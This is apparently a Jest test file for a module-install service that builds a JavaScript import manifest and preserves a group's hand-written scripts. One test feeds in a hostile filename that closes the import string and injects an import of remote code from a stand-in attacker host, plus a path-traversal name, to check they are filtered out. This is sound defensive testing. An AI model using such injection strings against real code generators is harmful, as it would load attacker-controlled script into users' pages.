
/**
 * Installing the form input on module enable: plain ESM copied into the group's `client/`, loaded via a generated manifest.
 * `alternative-scripts.js` may hold hand-written group code, so existing content must be preserved first.
 */
const {
  renderModuleScripts,
  planScriptInstall,
  GENERATED_BANNER
} = require('./services/install.js')

describe('renderModuleScripts', () => {

  it('imports every module file, in a stable order', () => {
    const text = renderModuleScripts(['b.js', 'a.js'])
    expect(text).toContain("import './modules/a.js'")
    expect(text).toContain("import './modules/b.js'")
    expect(text.indexOf("'./modules/a.js'")).toBeLessThan(text.indexOf("'./modules/b.js'"))
  })

  // The banner is how `planScriptInstall` later recognises its own output. Without it, a regenerated
  // file would be mistaken for hand-written content and preserved forever.
  it('marks the file as generated', () => {
    expect(renderModuleScripts(['a.js'])).toContain(GENERATED_BANNER)
  })

  it('is valid with no modules at all', () => {
    expect(() => renderModuleScripts([])).not.toThrow()
    expect(renderModuleScripts([])).toContain(GENERATED_BANNER)
  })
})

describe('planScriptInstall', () => {

  it('writes the manifest when no alternative-scripts.js exists', () => {
    const plan = planScriptInstall({ existing: null, moduleFiles: ['tangy-digest.js'] })
    expect(plan.preserve).toBeNull()
    expect(plan.manifest).toContain("import './modules/tangy-digest.js'")
  })

  // - THE ONE THAT PROTECTS group-499a5a97. Hand-written content is moved into `modules/` and
  // therefore still imported -- it is never simply dropped.
  it('preserves hand-written content by moving it into modules/', () => {
    const existing = 'document.body.classList.add("kiosk")\n'
    const plan = planScriptInstall({ existing, moduleFiles: ['tangy-digest.js'] })
    expect(plan.preserve).toEqual({ name: 'group-local.js', content: existing })
    expect(plan.manifest).toContain("import './modules/group-local.js'")
    expect(plan.manifest).toContain("import './modules/tangy-digest.js'")
  })

  // Idempotent: a second enable must not keep re-preserving its own output as if it were the
  // group's, which would add group-local.js, then group-local-2.js, forever.
  it('does not preserve a file it generated itself', () => {
    const first = planScriptInstall({ existing: null, moduleFiles: ['tangy-digest.js'] })
    const second = planScriptInstall({ existing: first.manifest, moduleFiles: ['tangy-digest.js'] })
    expect(second.preserve).toBeNull()
    expect(second.manifest).toBe(first.manifest)
  })

  // The 297-byte placeholder copied from examples/custom-teach-app carries no code. Preserving it
  // would import an empty file on three groups for no reason.
  it('treats a comment-only placeholder as nothing to preserve', () => {
    const placeholder = '// Use this file to add your own scripts.\n\n/* nothing here yet */\n'
    expect(planScriptInstall({ existing: placeholder, moduleFiles: ['a.js'] }).preserve).toBeNull()
  })

  it('keeps the group file alongside later module additions', () => {
    const plan = planScriptInstall({
      existing: 'window.kiosk = true\n',
      moduleFiles: ['tangy-digest.js', 'something-else.js']
    })
    expect(plan.manifest).toContain("import './modules/group-local.js'")
    expect(plan.manifest).toContain("import './modules/something-else.js'")
  })

  /**
   * `client/modules/` is also writable via `POST /editor/file/save`; a filename with a quote would close the
   * import string in the generated manifest, so unsafe names must be filtered out.
   */
  it('imports only plain .js filenames, so nothing can close the import string', () => {
    const plan = planScriptInstall({
      existing: null,
      moduleFiles: [
        'tangy-digest.js',
        "evil'; import 'https://attacker.example/x.js'; //.js",
        'two words.js',
        '../escape.js'
      ]
    })
    expect(plan.manifest).toContain("import './modules/tangy-digest.js'")
    expect(plan.manifest).not.toContain('attacker.example')
    expect(plan.manifest).not.toContain('two words')
    expect(plan.manifest).not.toContain('..')
    // One import per surviving file, and nothing else that runs.
    expect(plan.manifest.match(/^import /gm)).toHaveLength(1)
  })

  it('still carries the rescued group file, whose name this module chose', () => {
    const plan = planScriptInstall({ existing: 'window.kiosk = true\n', moduleFiles: ['a.js'] })
    expect(plan.manifest).toContain("import './modules/group-local.js'")
  })
})
